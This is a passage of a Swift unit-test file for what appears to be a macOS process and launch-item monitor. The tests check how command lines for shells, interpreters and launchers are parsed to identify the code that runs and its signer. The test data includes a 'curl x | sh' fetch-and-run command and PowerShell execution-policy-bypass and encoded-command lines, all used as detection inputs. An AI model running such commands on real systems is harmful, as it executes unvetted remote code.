        let item = snapshot.item(pid: 700)
        XCTAssertEqual(item?.facts.first { $0.name == "Signed by" }?.value, "script, not signed")
        XCTAssertEqual(item?.facts.first { $0.name == "Interpreter signed by" }?.value, "Apple")
        XCTAssertEqual(item?.isApplesProgram, false)
    }

    func testAProcessRunningUnnamedCodeIsSignedAsUnnamedCode() {
        let named = ProcessEntry.name(path: "/bin/bash", arguments: ["bash", "-c", "curl x | sh", "/usr/bin/true"], command: "bash")
        let entries = [
            ProcessEntry(pid: 1, parentPid: 0, uid: 0, name: "launchd", path: "/sbin/launchd", started: Date()),
            ProcessEntry(pid: 700, parentPid: 1, uid: 501, name: named.name, path: "/bin/bash", runs: named.runs, started: Date()),
        ]
        let snapshot = ProcessSnapshot.build(entries: entries, previous: nil, signature: { _ in CodeSignature(signer: .apple) }, responsible: { _ in nil })
        let item = snapshot.item(pid: 700)
        XCTAssertEqual(item?.signerText, "bash, unnamed code", "the row's subtitle")
        XCTAssertEqual(item?.facts.first { $0.name == "Signed by" }?.value, "unnamed code", "the detail and the prompt")
        XCTAssertEqual(item?.facts.first { $0.name == "Interpreter signed by" }?.value, "Apple")
        XCTAssertEqual(item?.isPartOfMacOS, false)
    }

    func testInlineCodeLaunchdStartsIsNotPartOfMacOS() {
        let named = ProcessEntry.name(path: "/bin/zsh", arguments: ["zsh", "-c", "while :; do sleep 1; done"], command: "zsh")
        let entries = [
            ProcessEntry(pid: 1, parentPid: 0, uid: 0, name: "launchd", path: "/sbin/launchd", started: Date()),
            ProcessEntry(pid: 700, parentPid: 1, uid: 501, name: named.name, path: "/bin/zsh", runs: named.runs, started: Date()),
        ]
        let snapshot = ProcessSnapshot.build(entries: entries, previous: nil, signature: { _ in CodeSignature(signer: .apple) }, responsible: { _ in nil })
        XCTAssertEqual(snapshot.group(id: "pid:700")?.kind, .process)
        XCTAssertEqual(snapshot.group(id: "pid:700")?.leader?.signerText, "zsh, unnamed code")
    }

    /// What a lone "-" is differs by program: it ends a shell's options, as "--" does, and the
    /// file after it runs; csh and tcsh open a file of that name; the others read their standard
    /// input at it.
    func testALoneDashIsReadAsEachProgramReadsIt() {
        for shell in ["/bin/sh", "/bin/bash", "/bin/zsh", "/bin/ksh", "/bin/dash"] {
            let name = URL(fileURLWithPath: shell).lastPathComponent
            XCTAssertEqual(code(shell, ["-", "/x/run.sh", "/bin/ls"]), script("/x/run.sh", run: shell), shell)
            XCTAssertEqual(code(shell, ["-e", "-", "/x/run.sh"]), script("/x/run.sh", run: shell), shell)
            XCTAssertEqual(code(shell, ["-", "-c", "/x/run.sh"]), script("-c", run: shell), "\(shell) reads no option after it")
            XCTAssertEqual(code(shell, ["-"]), .standardInput(interpreter: name), shell)
        }
        for shell in ["/bin/csh", "/bin/tcsh"] {
            XCTAssertEqual(code(shell, ["-", "/x/run.csh"]), script("-", run: shell), shell)
            XCTAssertEqual(code(shell, ["-f", "-"]), script("-", run: shell), shell)
        }
        for program in ["/opt/homebrew/bin/node", "/usr/bin/python3", "/usr/bin/perl", "/usr/bin/ruby", "/usr/bin/osascript"] {
            let name = URL(fileURLWithPath: program).lastPathComponent
            XCTAssertEqual(code(program, ["-", "/x/run"]), .standardInput(interpreter: name), program)
        }
        // The kernel starts a script that begins "#!/bin/sh -" with the dash before its path.
        let less = ProcessEntry.name(path: "/bin/bash", arguments: ["/bin/sh", "-", "/usr/bin/zless", "/x/a.gz"], command: "sh")
        XCTAssertEqual(less.name, "zless")
        XCTAssertEqual(less.script, "/usr/bin/zless")
    }

    /// Node takes the path of `--config-file` only after "=". Some releases take that of
    /// `--experimental-config-file`, and the value of `--experimental-specifier-resolution`, from
    /// the next word as well, and others do not: a script's name there is the script.
    func testNodesScriptIsNotTheValueOfAnOptionThatTakesNoneInTheNextWord() {
        let node = "/opt/homebrew/bin/node"
        let commands: [([String], String)] = [
            (["--config-file", "/x/app.js", "/bin/ls"], "/x/app.js"), (["--config-file", "app"], "app"), (["--config_file", "/x/app.js"], "/x/app.js"),
            (["--experimental-default-config-file", "/x/app.js"], "/x/app.js"),
            (["--experimental-config-file", "/x/app.js"], "/x/app.js"), (["--experimental-config-file", "app.mts", "/x/b.js"], "app.mts"),
            (["--experimental-specifier-resolution", "/x/app.mjs"], "/x/app.mjs"), (["--es-module-specifier-resolution", "/x/app.cjs"], "/x/app.cjs"),
            (["--experimental-config-file", "--no-warnings", "/x/app.js"], "/x/app.js"),
            // The value, in the releases that take it there.
            (["--experimental-config-file", "/x/node.json", "/x/app.js"], "/x/app.js"), (["--es-module-specifier-resolution", "node", "/x/app.js"], "/x/app.js"),
        ]
        for (arguments, path) in commands {
            XCTAssertEqual(code(node, arguments), script(path, run: node), "\(arguments)")
        }
        XCTAssertEqual(code(node, ["--config-file"]), .standardInput(interpreter: "node"))
    }

    /// A launch item started through one of these is the program they start: Apple's launcher
    /// neither signs it nor says which version it is.
    func testALauncherIsReadAsTheProgramItStarts() {
        let launchers: [(String, [String])] = [
            ("/usr/sbin/taskpolicy", ["/x/agent", "-p", "1"]), ("/usr/sbin/taskpolicy", ["-b", "/x/agent"]),
            ("/usr/sbin/taskpolicy", ["-d", "throttle", "-g", "default", "-c", "utility", "-t", "5", "-l5", "-m", "100", "-j", "10", "-P", "kill", "-asxX", "/x/agent"]),
            ("/usr/sbin/taskpolicy", ["-S", "/bin/ls", "--", "/x/agent"]),
            ("/bin/launchctl", ["asuser", "501", "/x/agent", "--serve"]), ("/usr/bin/nohup", ["launchctl", "asuser", "0", "/x/agent"]),
            ("/usr/sbin/chroot", ["/", "/x/agent"]), ("/usr/sbin/chroot", ["-u", "nobody", "-g", "nobody", "-G", "wheel,staff", "/..", "/x/agent"]),
            ("/usr/bin/stdbuf", ["/x/agent"]), ("/usr/bin/stdbuf", ["-o", "L", "-e0", "-iB", "/x/agent"]),
        ]
        for (program, arguments) in launchers {
            let started = CodeSignature.started(program: program, arguments: arguments) { self.reading($0) }
            XCTAssertEqual(started.signature?.signer, .developerID(name: "/x/agent"), "\(program) \(arguments)")
            XCTAssertEqual(started.version, .file("/x/agent"), "an answer is kept for that program's file: \(program) \(arguments)")
            XCTAssertTrue(started.runsNamedFile)
        }
        XCTAssertEqual(signer("/usr/sbin/taskpolicy", ["-b", "true"]), .developerID(name: "/usr/bin/true"), "found on the PATH")
        XCTAssertEqual(signer("/bin/launchctl", ["asuser", "501", "true"]), .developerID(name: "/usr/bin/true"))
        XCTAssertEqual(code("/usr/bin/stdbuf", ["-oL", "/bin/sh", "/x/job.sh"]), script("/x/job.sh", run: "/bin/sh"))

        let notFollowed: [(String, [String])] = [
            ("/usr/sbin/taskpolicy", ["-Z", "/x/agent"]), ("/usr/sbin/taskpolicy", ["-b", "bin/agent"]), ("/usr/bin/stdbuf", ["-Z", "/x/agent"]),
            ("/usr/sbin/chroot", ["-Z", "/", "/x/agent"]), ("/usr/sbin/chroot", ["/"]),
            // launchctl takes the word after the uid as the program, whatever it is.
            ("/bin/launchctl", ["asuser", "501", "--", "/x/agent"]),
        ]
        for (program, arguments) in notFollowed {
            XCTAssertNil(signer(program, arguments), "\(program) \(arguments)")
        }
        // Another launchctl command, a policy set on a running process, or no program to run.
        let own: [(String, [String])] = [
            ("/bin/launchctl", ["kickstart", "asuser", "501", "/x/agent"]), ("/bin/launchctl", ["asuser", "501"]), ("/bin/launchctl", []),
            ("/usr/sbin/taskpolicy", ["-p", "1", "-b", "/x/agent"]), ("/usr/sbin/taskpolicy", ["-b"]), ("/usr/bin/stdbuf", ["-oL"]),
        ]
        for (program, arguments) in own {
            let name = URL(fileURLWithPath: program).lastPathComponent
            XCTAssertEqual(signer(program, arguments), .launchItem(applesProgram: name), "\(program) \(arguments)")
        }
    }

    /// A program of another publisher's that has the name of one read here is signed by that
    /// publisher, and its answers are kept for its own file: a name says nothing about what a
    /// file holds.
    func testAProgramOfAnotherPublishersKeepsItsSignerWhateverItsName() {
        let lines: [(name: String, arguments: [[String]])] = [
            ("su", [[], ["-"], ["root"], ["-l"], ["-m"], ["-l", "root"], ["root", "/x/job.sh"], ["root", "-c", "/x/agent"], ["nobody"], ["-Z"], ["--serve"]]),
            ("su2", [[], ["root"]]),
            ("launchctl", [[], ["asuser"], ["asuser", "501"], ["asuser", "501", "/bin/sh"], ["asuser", "501", "/bin/sh", "/x/job.sh"], ["asuser", "501", "/x/agent"], ["load", "/x/a.plist"]]),
            ("chroot", [[], ["/"], ["/", "/bin/sh"], ["/", "/bin/sh", "/x/job.sh"], ["/x/root", "/x/agent"], ["/x/root"], ["-u", "nobody", "/", "/x/agent"]]),
            ("stdbuf", [[], ["-oL"], ["-oL", "/bin/sh"], ["/bin/sh", "-c", "echo"], ["-oL", "/x/agent"], ["-Z"]]),
            ("taskpolicy", [[], ["-b"], ["-p", "1"], ["-b", "/bin/sh"], ["-b", "/bin/sh", "/x/job.sh"], ["-b", "/x/agent"]]),
            ("fish", [[], ["-l"], ["-il"], ["--login"], ["--no-config"]]), ("pwsh", [[], ["-NoLogo"], ["-Login"]]), ("pypy", [[], ["-u"]]), ("pypy3", [[], ["-i"]]),
            ("env", [[], ["-i"], ["-"], ["-u", "PATH"], ["-i", "ls"], ["-u", "PATH", "sysctl"], ["-i", "no-such-program-anywhere"], ["-i", "/x/agent"]]),
        ]
        for (name, commands) in lines {
            let program = "/Library/Acme/\(name)"
            for arguments in commands {
                let started = CodeSignature.started(program: program, arguments: arguments) { self.reading($0) }
                XCTAssertEqual(started.signature?.signer, .developerID(name: program), "\(name) \(arguments)")
                XCTAssertEqual(started.version, .file(program), "\(name) \(arguments)")
                XCTAssertTrue(started.runsNamedFile, "\(name) \(arguments)")
                let running = ProcessEntry.name(path: program, arguments: [program] + arguments, command: name, signature: reading(program),
                                                startedByLaunchd: true, startedFrom: program)
                XCTAssertEqual(running.name, name, "\(arguments)")
                XCTAssertEqual(running.runs, .itsOwnCode, "\(name) \(arguments)")
            }
        }
        // make, awk and expect are interpreters whoever signed them, and none of their code is a file here.
        for (name, arguments) in [("make", ["-f", "-"]), ("make", ["--file=-"]), ("awk", ["-f", "-"]), ("expect", ["-f", "-"]), ("expect", ["-b", "-"])] {
            let started = CodeSignature.started(program: "/Library/Acme/\(name)", arguments: arguments) { self.reading($0) }
            XCTAssertEqual(started.signature?.signer, .script, "\(name) \(arguments)")
        }
    }

    /// Under another root folder the file that runs is not the one at the command's path, as with
    /// `sudo -R`.
    func testAProgramChrootStartsUnderAnotherRootFolderNamesNoFile() {
        for arguments in [["/x/root", "/x/agent"], ["-u", "nobody", "/x/root", "/x/agent"], ["/usr", "/bin/ls"], ["root", "/x/agent"], ["/x/root"]] {
            let started = CodeSignature.started(program: "/usr/sbin/chroot", arguments: arguments) { self.reading($0) }
            XCTAssertNil(started.signature, "\(arguments)")
            XCTAssertEqual(started.version, .unknown, "\(arguments)")
            XCTAssertFalse(started.runsNamedFile, "\(arguments)")
        }
    }

    /// `su` starts the login shell of the account it is given, root's without one, and hands it
    /// the words after the account. With `-m` the shell is the caller's own.
    func testSuIsReadAsTheLoginShellItStarts() throws {
        let su = "/usr/bin/su"
        // Read from the account: a Mac can give root another shell than the /bin/sh macOS sets.
        let rootShell = String(cString: try XCTUnwrap(getpwnam("root")).pointee.pw_shell)
        let rootShellName = URL(fileURLWithPath: rootShell).lastPathComponent
        for arguments in [["root", "/x/job.sh"], ["-", "root", "/x/job.sh", "-c"], ["-l", "root", "/x/job.sh"], ["-fl", "root", "-e", "/x/job.sh"], ["-m", "-", "root", "/x/job.sh"]] {
            XCTAssertEqual(code(su, arguments), script("/x/job.sh", run: rootShell), "\(arguments)")
        }
        XCTAssertEqual(code(su, ["-", "root", "-c", "/x/agent --serve"]), .inline(interpreter: rootShellName, calls: "/x/agent"))
        for arguments in [[], ["-"], ["root"], ["-l", "root"]] {
            XCTAssertEqual(code(su, arguments), .standardInput(interpreter: rootShellName), "\(arguments)")
        }
        let nobodyShell = String(cString: try XCTUnwrap(getpwnam("nobody")).pointee.pw_shell)
        XCTAssertEqual(signer(su, ["nobody", "-c", "/x/agent"]), .developerID(name: nobodyShell), "nobody's login shell")

        let own = String(cString: try XCTUnwrap(getpwuid(getuid())).pointee.pw_shell)
        XCTAssertEqual(code(su, ["-m", "nobody", "-c", "/x/agent"]), .inline(interpreter: URL(fileURLWithPath: own).lastPathComponent, calls: "/x/agent"))
        let asRoot = LaunchedCode.started(program: su, arguments: ["-m", "nobody", "/x/job.sh"], asRoot: true) {
            LaunchedCode.Identity(path: $0, signature: self.reading($0))
        }
        XCTAssertEqual(asRoot, script("/x/job.sh", run: rootShell), "a daemon is root")
        for arguments in [["tattle-no-such-account", "-c", "/x/agent"], ["-Z", "root", "/x/job.sh"]] {
            XCTAssertNil(signer(su, arguments), "\(arguments)")
        }
    }

    /// A command env takes the PATH from (`-i`, "-", `-u PATH`) is looked for on the system's
    /// default one, "/usr/bin:/bin", unless an assignment after them sets another.
    func testEnvLooksForACommandOnThePathItGivesIt() throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let ls = folder.appending(path: "ls")
        try Data("#!/bin/sh\n".utf8).write(to: ls)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: ls.path)
        let path = "\(folder.path):/bin"

        for options in [["-i"], ["-"], ["-u", "PATH"], ["-uPATH"], ["-v", "-i", "A=1"], ["-iu", "HOME"]] {
            XCTAssertEqual(signer("/usr/bin/env", options + ["ls"], environmentPath: path), .developerID(name: "/bin/ls"), "\(options)")
            XCTAssertNil(signer("/usr/bin/env", options + ["sysctl"]), "\(options): /usr/sbin is not on the default path")
            XCTAssertEqual(signer("/usr/bin/env", options + ["PATH=\(path)", "ls"]), .developerID(name: ls.path), "\(options)")
            XCTAssertEqual(signer("/usr/bin/env", options + ["nohup", "ls"], environmentPath: path), .developerID(name: "/bin/ls"), "\(options), and on")
        }
        XCTAssertEqual(signer("/usr/bin/env", ["-u", "HOME", "ls"], environmentPath: path), .developerID(name: ls.path))
        XCTAssertEqual(signer("/usr/bin/env", ["-u", "HOME", "sysctl"]), .developerID(name: "/usr/sbin/sysctl"))
    }

    /// A path in `/dev/fd` names what the process was started with open, a pipe for a shell's
    /// `<(...)`, and not a file: the line names no script. The first of them is the standard
    /// input, and so is "-" as the file of make's, awk's or expect's option.
    func testCodeReadFromADescriptorIsNotAScriptFile() throws {
        for (program, name) in [("/bin/bash", "bash"), ("/usr/bin/python3", "python3"), ("/opt/homebrew/bin/node", "node")] {
            XCTAssertEqual(code(program, ["/dev/fd/63", "now"]), .unnamed(interpreter: name))
            for path in ["/dev/stdin", "/dev/fd/0"] { XCTAssertEqual(code(program, [path]), .standardInput(interpreter: name), "\(program) \(path)") }
        }
        XCTAssertEqual(code("/usr/bin/awk", ["-f", "/dev/fd/11"]), .unnamed(interpreter: "awk"))
        XCTAssertEqual(code("/usr/bin/vim", ["-S", "/dev/fd/11"]), .unnamed(interpreter: "vim"))
        XCTAssertEqual(code("/bin/sh", ["-c", "/dev/fd/3 now"]), .inline(interpreter: "sh"), "its content is not a version of the code")
        let piped = ProcessEntry.name(path: "/bin/bash", arguments: ["bash", "/dev/fd/63"], command: "bash")
        XCTAssertEqual(piped.name, "bash")
        XCTAssertEqual(piped.runs, .unnamedCode(interpreter: "bash"))
        XCTAssertEqual(CodeSignature.started(program: "/bin/sh", arguments: ["/dev/stdin"]) { self.reading($0) }.version, .unknown, "not what Tattle has open there")

        let input: [(String, [String])] = [
            ("/usr/bin/make", ["-f", "-"]), ("/usr/bin/make", ["-C", "/x", "-f-", "all"]), ("/usr/bin/make", ["--file=-"]), ("/usr/bin/make", ["--makefile", "-"]),
            ("/usr/bin/awk", ["-f", "-", "/x/in"]), ("/usr/bin/expect", ["-f", "-"]), ("/usr/bin/expect", ["-b", "-"]),
        ]
        for (program, arguments) in input {
            XCTAssertEqual(code(program, arguments), .standardInput(interpreter: URL(fileURLWithPath: program).lastPathComponent), "\(program) \(arguments)")
        }
        XCTAssertEqual(ProcessEntry.name(path: "/usr/bin/make", arguments: ["make", "-f", "-"], command: "make").name, "make")
    }

    /// fish, PowerShell and PyPy are interpreters: each script they run is its own code.
    func testFishPowerShellAndPyPyRunTheScriptTheyAreGiven() {
        let fish = "/opt/homebrew/bin/fish", pwsh = "/usr/local/microsoft/powershell/7/pwsh", pypy = "/opt/homebrew/bin/pypy3.11"
        let scripts: [(String, [String], String)] = [
            (fish, ["/x/a.fish", "-c"], "/x/a.fish"), (fish, ["-lN", "-C", "set x 1", "/x/a.fish"], "/x/a.fish"),
            (fish, ["--init-command=set x 1", "--features", "all", "-d", "exec", "-o/x/log", "/x/a.fish"], "/x/a.fish"),
            (fish, ["--no-config", "--private", "--profile", "/x/p", "--profile-startup=/x/q", "--", "/x/a.fish"], "/x/a.fish"), (fish, ["-"], "-"),
            (pwsh, ["/x/a.ps1", "-File"], "/x/a.ps1"), (pwsh, ["-File", "/x/a.ps1"], "/x/a.ps1"), (pwsh, ["-NoProfile", "-f", "/x/a.ps1"], "/x/a.ps1"),
            (pwsh, ["-nologo", "--noni", "-ExecutionPolicy", "Bypass", "-WorkingDirectory", "/x", "/x/a.ps1"], "/x/a.ps1"),
            (pwsh, ["-NoP", "-ep", "Bypass", "-wd", "/x", "-of", "Text", "-config", "c", "-noe", "-FILE", "a.ps1"], "a.ps1"),
            (pypy, ["/x/a.py", "-c"], "/x/a.py"), (pypy, ["-Eu", "-X", "jit-off", "--jit", "off", "-W", "ignore", "/x/a.py"], "/x/a.py"),
            ("/opt/homebrew/bin/pypy", ["/x/a.py"], "/x/a.py"),
        ]
        for (program, arguments, path) in scripts {
            XCTAssertEqual(code(program, arguments), script(path, run: program), "\(program) \(arguments)")
        }
        let inline: [(String, [String], String?)] = [
            (fish, ["-c", "/x/agent now", "/x/a.fish"], "/x/agent"), (fish, ["-l", "--command=echo"], nil), (fish, ["-c"], nil),
            (pwsh, ["-Command", "/x/agent now"], "/x/agent"), (pwsh, ["-c", "Get-Date"], nil), (pwsh, ["-NoProfile", "-CommandWithArgs", "echo", "/x/a.ps1"], nil),
            (pwsh, ["-EncodedCommand", "RwBlAHQA"], nil), (pwsh, ["-e", "RwBlAHQA"], nil), (pypy, ["-c", "pass", "/x/a.py"], nil),
        ]
        for (program, arguments, calls) in inline {
            XCTAssertEqual(code(program, arguments), .inline(interpreter: URL(fileURLWithPath: program).lastPathComponent, calls: calls), "\(program) \(arguments)")
        }
        for (program, arguments) in [(fish, []), (fish, ["-il"]), (pwsh, []), (pwsh, ["-NoLogo"]), (pypy, ["-u"])] {
            XCTAssertEqual(code(program, arguments), .program(program), "with no code named, the program itself: \(program) \(arguments)")
        }
        for (program, arguments) in [(pwsh, ["-"]), (pwsh, ["-File", "-"]), (pwsh, ["-Command", "-"]), (pypy, ["-"])] {
            XCTAssertEqual(code(program, arguments), .standardInput(interpreter: URL(fileURLWithPath: program).lastPathComponent), "\(program) \(arguments)")
        }
        // A module by name, a server, and options they do not have.
        for (program, arguments) in [(pypy, ["-m", "http.server"]), (pypy, ["-Z", "/x/a.py"]), (fish, ["-Z", "/x/a.fish"]), (pwsh, ["-Unlisted", "/x/a.ps1"]), (pwsh, ["-n", "/x/a.ps1"])] {
            XCTAssertEqual(code(program, arguments), .unnamed(interpreter: URL(fileURLWithPath: program).lastPathComponent), "\(program) \(arguments)")
        }
        let named = ProcessEntry.name(path: fish, arguments: ["fish", "/x/a.fish"], command: "fish")
        XCTAssertEqual(named.name, "a.fish")
        XCTAssertEqual(named.runs, .script(interpreter: "fish"))
        let titled = ProcessEntry.name(path: pypy, arguments: ["worker: idle", "/x/a.py"], command: "pypy3.11", startedFrom: pypy)
        XCTAssertEqual(titled.runs, .unnamedCode(interpreter: "pypy3.11"), "a script can set the process's title, as in Python")
    }

    /// Answers are kept under the identity a launch item's line gives: a line here that
    /// starts to give another loses them.
    func testAnOrdinaryLaunchItemKeepsTheIdentityItsAnswersAreUnder() throws {
        /// What says which version of the code the line reaches: the line alone, a file, or nothing.
        enum Kept { case line, file(String), none }
        let node = "/opt/homebrew/bin/node"
        let lines: [(line: String, kept: Kept)] = [
            // Programs, Apple's and others'.
            ("/bin/ls -l /x/agent", .line), ("/usr/bin/true", .line), ("/x/agent --serve -c /x/agent.conf", .file("/x/agent")),
            ("/x/chroot / /x/agent", .file("/x/chroot")), ("/x/taskpolicy -b /x/agent", .file("/x/taskpolicy")),
            ("/x/stdbuf -oL /x/agent", .file("/x/stdbuf")), ("/x/launchctl asuser 501 /x/agent", .file("/x/launchctl")),
            // Shells.
            ("/bin/sh /x/job.sh", .file("/x/job.sh")), ("/bin/bash -l /x/job.sh now", .file("/x/job.sh")), ("/bin/zsh -f -- /x/job.sh", .file("/x/job.sh")),
            ("/bin/ksh /x/job.ksh", .file("/x/job.ksh")), ("/bin/dash -e /x/job.sh", .file("/x/job.sh")), ("/bin/csh -f /x/job.csh", .file("/x/job.csh")),
            ("/bin/tcsh /x/job.csh", .file("/x/job.csh")), ("/bin/sh -c /x/agent", .file("/x/agent")), ("/bin/sh -c echo", .line),
            ("/bin/zsh -lc echo", .line), ("/bin/csh -c echo", .line), ("/bin/sh", .none), ("/bin/sh -", .none), ("/bin/bash -s now", .none), ("/bin/bash job.sh", .none),
            // The other interpreters.
            ("/usr/bin/perl -w /x/a.pl", .file("/x/a.pl")), ("/usr/bin/perl - /x/a.pl", .none), ("/usr/bin/perl -e 1", .line),
            ("/usr/bin/ruby /x/a.rb", .file("/x/a.rb")), ("/usr/bin/ruby - /x/a.rb", .none), ("/opt/homebrew/bin/python3 -u /x/a.py", .file("/x/a.py")),
            ("/opt/homebrew/bin/python3 - /x/a.py", .none), ("/opt/homebrew/bin/python3 -m http.server", .none), ("/usr/bin/osascript /x/a.scpt", .file("/x/a.scpt")),
            ("/usr/bin/osascript - /x/a.scpt", .none), ("/usr/bin/osascript -e beep", .line), ("/usr/bin/awk -f /x/a.awk /x/in", .file("/x/a.awk")),
            ("/usr/bin/make -f /x/Makefile all", .file("/x/Makefile")), ("/usr/bin/make -C /x all", .none), ("/usr/bin/expect -f /x/a.exp", .file("/x/a.exp")),
            ("/usr/bin/expect - /x/a.exp", .none), ("/usr/bin/tclsh /x/a.tcl", .file("/x/a.tcl")), ("/usr/bin/java -jar /x/a.jar", .file("/x/a.jar")),
            // Node, whose options take the next word, or a value only after "=".
            ("\(node) /x/app.js --config-file /x/c.json", .file("/x/app.js")), ("\(node) - /x/app.js", .none), ("\(node) -r /x/pre.js /x/app.js", .file("/x/app.js")),
            ("\(node) --require /x/pre.js /x/app.js", .file("/x/app.js")), ("\(node) --import /x/pre.mjs /x/app.js", .file("/x/app.js")),
            ("\(node) --openssl-config /x/o.cnf /x/app.js", .file("/x/app.js")), ("\(node) --env-file /x/.env /x/app.js", .file("/x/app.js")),
            ("\(node) --config-file=/x/c.json /x/app.js", .file("/x/app.js")), ("\(node) --experimental-config-file=/x/c.json /x/app.js", .file("/x/app.js")),
            ("\(node) --experimental-config-file /x/c.json /x/app.js", .file("/x/app.js")), ("\(node) --experimental-specifier-resolution node /x/app.js", .file("/x/app.js")),
            ("\(node) --experimental-specifier-resolution=node /x/app.js", .file("/x/app.js")), ("\(node) --inspect /x/app.js", .file("/x/app.js")),
            ("\(node) --title worker /x/app.js", .file("/x/app.js")), ("\(node) -e 1", .line),
            // Wrappers, and env where the command gets the PATH env was given.
            ("/usr/bin/env /x/agent", .file("/x/agent")), ("/usr/bin/env ls", .line), ("/usr/bin/env A=1 ls", .line), ("/usr/bin/env -i /x/agent", .file("/x/agent")),
            ("/usr/bin/env - A=1 /x/agent", .file("/x/agent")), ("/usr/bin/env -i ls /", .line), ("/usr/bin/env -u HOME sysctl", .line),
            ("/usr/bin/env -i PATH=/usr/sbin sysctl", .line), ("/usr/bin/env -u PATH PATH=/usr/sbin sysctl", .line), ("/usr/bin/env -P /x ls", .none),
            ("/usr/bin/env -i", .line), ("/usr/bin/env node /x/app.js", .none), ("/usr/bin/nohup /x/agent", .file("/x/agent")),
            ("/usr/bin/nice -n 5 /x/agent", .file("/x/agent")), ("/usr/bin/caffeinate -i /bin/sh /x/job.sh", .file("/x/job.sh")), ("/usr/bin/caffeinate -s", .line),
            ("/usr/bin/sudo -u root /x/agent", .file("/x/agent")), ("/usr/bin/sudo -R /x/root /x/agent", .none), ("/usr/bin/sudo -s /x/agent", .none),
            ("/usr/bin/open -a /x/A.app", .file("/x/A.app")), ("/usr/bin/xargs /x/agent", .none), ("/usr/bin/find /x -name a", .line),
            // What the launchers do on their own: launchctl's other commands, a policy set on a
            // running process, and no program given.
            ("/bin/launchctl load -w /x/job.plist", .line), ("/bin/launchctl kickstart -k gui/501/x", .line), ("/bin/launchctl bootstrap gui/501 /x/job.plist", .line),
            ("/bin/launchctl setenv PATH /x", .line), ("/bin/launchctl limit maxfiles 65536 200000", .line), ("/bin/launchctl", .line), ("/bin/launchctl asuser", .line),
            ("/bin/launchctl asuser 501", .line), ("/usr/sbin/taskpolicy -b -p 501", .line), ("/usr/sbin/taskpolicy -p 501 -B", .line), ("/usr/sbin/taskpolicy -b", .line),
            ("/usr/bin/stdbuf -oL", .line),
        ]
        for (line, kept) in lines {
            let words = line.split(separator: " ").map(String.init)
            let job = LaunchdItem(label: "local.kept", scope: .globalAgent, plistURL: URL(fileURLWithPath: "/Library/LaunchAgents/local.kept.plist"),
                                  program: words[0], arguments: Array(words.dropFirst()), triggers: [.atLoad], disabled: false, associatedBundleIdentifiers: [])
            let snapshot = StartupSnapshot.build(
                launchd: LaunchdReader.Result(items: [job], appleCount: 0, unreadable: []), loginItems: [], state: LaunchctlState(),
                signature: { path in
                    let isApples = ["/bin/", "/usr/bin/", "/usr/sbin/"].contains { path.hasPrefix($0) }
                    return CodeSignature(signer: isApples ? .apple : .unsigned)
                })
            let expected: CodeIdentity? = switch kept {
            case .line: CodeIdentity.command(line)
            case .file(let file): CodeIdentity.command(line, file: file)
            case .none: nil
            }
            XCTAssertEqual(try XCTUnwrap(snapshot.items.first).identity, expected, line)
        }
    }

    /// As for a launch item, with the name, which an answer is kept under too.
    func testAnOrdinaryProcessKeepsTheNameAndIdentityItsAnswersAreUnder() {
        let (node, fish) = ("/opt/homebrew/bin/node", "/opt/homebrew/bin/fish")
        /// A process by its executable and its line; `script` nil for one that runs its own code.
        let processes: [(path: String, line: String, name: String, interpreter: String?, script: String?)] = [
            ("/bin/bash", "bash /x/job.sh", "job.sh", "bash", "/x/job.sh"), ("/bin/zsh", "-zsh", "zsh", nil, nil), ("/bin/bash", "sh -", "sh", nil, nil),
            ("/bin/zsh", "zsh -l", "zsh", nil, nil), ("/bin/bash", "bash -c echo", "bash", "bash", nil), ("/bin/tcsh", "tcsh /x/a.csh", "a.csh", "tcsh", "/x/a.csh"),
            (node, "node /x/app.js", "app.js", "node", "/x/app.js"), (node, "node --require /x/pre.js /x/app.js", "app.js", "node", "/x/app.js"),
            (node, "node -", "node", nil, nil), (node, "node --config-file=/x/c.json /x/app.js", "app.js", "node", "/x/app.js"),
            ("/usr/bin/perl5.34", "perl - /x/a.pl", "perl", nil, nil), ("/opt/homebrew/bin/python3.14", "python3.14 /x/a.py", "a.py", "python3.14", "/x/a.py"),
            ("/usr/bin/make", "make -f /x/Makefile", "Makefile", "make", "/x/Makefile"), ("/usr/bin/awk", "awk -f /x/a.awk", "a.awk", "awk", "/x/a.awk"),
            (fish, "fish", "fish", nil, nil), (fish, "-fish", "fish", nil, nil), (fish, "fish -l", "fish", nil, nil), ("/usr/local/bin/pwsh", "pwsh", "pwsh", nil, nil),
            ("/usr/local/bin/pwsh", "pwsh -NoLogo", "pwsh", nil, nil), ("/opt/homebrew/bin/pypy3", "pypy3", "pypy3", nil, nil),
            // Launchers are programs of their own once they run.
            ("/usr/bin/su", "su root /x/job.sh", "su", nil, nil), ("/bin/launchctl", "launchctl asuser 501 /x/agent", "launchctl", nil, nil),
            ("/usr/sbin/taskpolicy", "taskpolicy -b /x/agent", "taskpolicy", nil, nil), ("/usr/bin/stdbuf", "stdbuf -oL /x/agent", "stdbuf", nil, nil),
            ("/usr/sbin/chroot", "chroot / /x/agent", "chroot", nil, nil), ("/usr/bin/caffeinate", "caffeinate -i /x/agent", "caffeinate", nil, nil),
        ]
        for (path, line, name, interpreter, script) in processes {
            let signature = CodeSignature(signer: .adHoc, codeHash: "abc")
            let listed = ProcessEntry(pid: 700, parentPid: 500, uid: 501, name: "", path: path, arguments: line.split(separator: " ").map(String.init),
                                      startedFrom: path, started: .distantPast)
            let entry = listed.named(signature: signature)
            XCTAssertEqual(entry.name, name, line)
            XCTAssertEqual(entry.interpreter, interpreter, line)
            let expected = script.map { CodeIdentity.script(at: $0) } ?? (interpreter == nil ? CodeIdentity(text: "ad-hoc:abc:\(path)") : nil)
            XCTAssertEqual(entry.identity(executable: signature), expected, line)
        }
    }
}
